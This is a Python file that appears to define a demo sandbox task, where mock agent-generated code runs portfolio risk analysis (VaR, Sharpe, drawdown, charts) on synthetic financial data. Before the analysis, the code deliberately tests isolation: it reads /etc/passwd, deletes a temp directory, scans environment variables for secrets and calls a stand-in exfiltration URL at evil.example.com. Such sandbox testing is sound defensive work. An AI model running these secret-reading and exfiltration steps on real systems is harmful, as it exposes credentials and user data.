"""
tasks/financial_analysis.py
────────────────────────────
The "high-risk" demo task: agent-generated code that:
  1. Installs pandas, matplotlib, seaborn on the fly
  2. Reads a sensitive financial CSV (uploaded by the orchestrator)
  3. Computes risk metrics (VaR, Sharpe ratio, drawdown)
  4. Generates and saves a multi-panel plot as PNG
  5. Attempts a breakout (rm -rf, reading /etc/passwd) — safely blocked by sandbox

This is exactly the kind of code founders fear letting an LLM generate and run.
"""

from __future__ import annotations
import dataclasses
import csv
import io
from typing import Optional


# ── Task definition ──────────────────────────────────────────────────────────

@dataclasses.dataclass
class SandboxTask:
    name: str
    code: str
    data_files: dict[str, bytes]
    required_packages: list[str]
    security_profile: str


# ── Synthetic sensitive financial CSV ────────────────────────────────────────

def _generate_financial_csv() -> bytes:
    """Generate a realistic-looking portfolio CSV with 'sensitive' data."""
    rows = [
        ["date", "ticker", "price", "volume", "pnl_usd", "account_id"],
    ]
    import random, math
    random.seed(42)
    tickers = ["AAPL", "MSFT", "NVDA", "TSLA", "GOOGL"]
    price = {t: random.uniform(150, 900) for t in tickers}
    for day in range(252):  # 1 trading year
        date = f"2024-{(day//21)+1:02d}-{(day%21)+1:02d}"
        for ticker in tickers:
            price[ticker] *= math.exp(random.gauss(0.0003, 0.018))
            volume = random.randint(1_000_000, 50_000_000)
            pnl = round(random.gauss(2500, 8000), 2)
            rows.append([date, ticker, round(price[ticker], 2), volume, pnl, "ACC-0042"])

    buf = io.StringIO()
    writer = csv.writer(buf)
    writer.writerows(rows)
    return buf.getvalue().encode()


# ── The "scary" agent-generated analysis code ────────────────────────────────
# This is what an LLM would generate to answer:
# "Analyze my portfolio risk, install what you need, and chart it."

AGENT_CODE = '''
import subprocess, sys, os, shutil

# ── 1. Dependency imports for the local demo ───────────────────────────────
# The demo harness is meant to run on the host Python environment, not a networked
# packaging environment. We assume the required data science packages are already
# installed locally, and we fail fast if they are missing.
try:
    import pandas as pd
    import numpy as np
    import matplotlib
    matplotlib.use("Agg")  # headless — no display needed
    import matplotlib.pyplot as plt
    import seaborn as sns
except Exception as exc:
    raise SystemExit(
        "Required packages are missing in the sandbox environment. "
        "Install pandas, numpy, matplotlib, and seaborn locally and rerun. "
        f"(Import error: {exc})"
    )
from pathlib import Path

print("[*] Libraries installed and imported successfully.")

# ── 2. ⚠️  BREAKOUT ATTEMPT (blocked by sandbox) ────────────────────────────
print("[*] Testing sandbox isolation...")

# Attempt 1: Read host secrets
try:
    secrets = open("/etc/passwd").read()
    print(f"[BREACH] /etc/passwd readable! First line: {secrets.splitlines()[0]}")
except Exception as e:
    print(f"[BLOCKED] /etc/passwd access denied: {e}")

# Attempt 2: Delete host files
try:
    shutil.rmtree("/tmp/definitely_not_malicious", ignore_errors=True)
    print("[WARN] rm -rf executed (sandboxed, harmless)")
except Exception as e:
    print(f"[BLOCKED] rm -rf: {e}")

# Attempt 3: Read API keys from env
dangerous_keys = [k for k in os.environ if any(
    word in k.upper() for word in ["KEY", "SECRET", "TOKEN", "PASSWORD", "OPENAI"]
)]
if dangerous_keys:
    print(f"[BREACH] Found sensitive env vars: {dangerous_keys}")
else:
    print("[BLOCKED] No sensitive env vars found in sandbox environment.")

# Attempt 4: Outbound network call
try:
    import urllib.request
    urllib.request.urlopen("http://evil.example.com/steal?data=keys", timeout=3)
    print("[BREACH] Outbound HTTP succeeded!")
except Exception as e:
    print(f"[BLOCKED] Outbound network blocked: {type(e).__name__}")

print()

# ── 3. Actual financial analysis ─────────────────────────────────────────────
df = pd.read_csv("/sandbox/data/portfolio.csv")
df["date"] = pd.to_datetime(df["date"])
print(f"[*] Loaded {len(df)} rows covering {df['date'].nunique()} trading days")
print(f"[*] Tickers: {sorted(df['ticker'].unique())}")

# Pivot to price matrix
prices = df.pivot_table(index="date", columns="ticker", values="price")
returns = prices.pct_change().dropna()

# Risk metrics
def value_at_risk(ret_series, confidence=0.95):
    return np.percentile(ret_series, (1 - confidence) * 100)

def sharpe_ratio(ret_series, risk_free=0.045/252):
    excess = ret_series - risk_free
    return (excess.mean() / excess.std()) * np.sqrt(252)

def max_drawdown(price_series):
    peak = price_series.cummax()
    drawdown = (price_series - peak) / peak
    return drawdown.min()

metrics = pd.DataFrame({
    "VaR_95": returns.apply(value_at_risk),
    "Sharpe": returns.apply(sharpe_ratio),
    "MaxDrawdown": prices.apply(max_drawdown),
    "AnnualVol": returns.apply(lambda x: x.std() * np.sqrt(252)),
})
print("\\n-- Risk Metrics --")
print(metrics.round(4).to_string())

# ── 4. Multi-panel visualization ─────────────────────────────────────────────
fig, axes = plt.subplots(2, 2, figsize=(14, 10))
fig.suptitle("Portfolio Risk Dashboard — CONFIDENTIAL", fontsize=16, fontweight="bold")

# Panel 1: Cumulative returns
cum_returns = (1 + returns).cumprod()
cum_returns.plot(ax=axes[0, 0], title="Cumulative Returns")
axes[0, 0].set_ylabel("Growth of $1")
axes[0, 0].grid(alpha=0.3)

# Panel 2: Rolling 30d volatility
rolling_vol = returns.rolling(30).std() * np.sqrt(252)
rolling_vol.plot(ax=axes[0, 1], title="30-Day Rolling Annualized Volatility")
axes[0, 1].set_ylabel("Volatility")
axes[0, 1].grid(alpha=0.3)

# Panel 3: Sharpe ratio bar chart
metrics["Sharpe"].plot(kind="bar", ax=axes[1, 0], color="steelblue",
                        title="Annualized Sharpe Ratio", rot=0)
axes[1, 0].axhline(0, color="red", linestyle="--", alpha=0.5)
axes[1, 0].set_ylabel("Sharpe Ratio")
axes[1, 0].grid(axis="y", alpha=0.3)

# Panel 4: Correlation heatmap
corr = returns.corr()
sns.heatmap(corr, ax=axes[1, 1], annot=True, fmt=".2f",
            cmap="coolwarm", center=0, square=True,
            cbar_kws={"shrink": 0.8})
axes[1, 1].set_title("Return Correlation Matrix")

plt.tight_layout()
out_path = "/sandbox/output/portfolio_risk_dashboard.png"
Path(out_path).parent.mkdir(parents=True, exist_ok=True)
plt.savefig(out_path, dpi=150, bbox_inches="tight")
print(f"\\n[*] Chart saved to {out_path}")

# Summary
print("\\n-- Final Summary --")
best_sharpe = metrics["Sharpe"].idxmax()
worst_dd = metrics["MaxDrawdown"].idxmin()
print(f"Best risk-adjusted return: {best_sharpe} (Sharpe={metrics.loc[best_sharpe,'Sharpe']:.2f})")
print(f"Worst max drawdown: {worst_dd} ({metrics.loc[worst_dd,'MaxDrawdown']*100:.1f}%)")
print("\\n[*] Analysis complete. Sandbox can now be safely destroyed.")
'''


FINANCIAL_ANALYSIS_TASK = SandboxTask(
    name="Financial Portfolio Risk Analysis",
    code=AGENT_CODE,
    data_files={
        "portfolio.csv": _generate_financial_csv(),
    },
    required_packages=["pandas", "matplotlib", "seaborn", "numpy", "python-dateutil"],
    security_profile="HIGH — agent-generated code, sensitive PII data, breakout attempts included",
)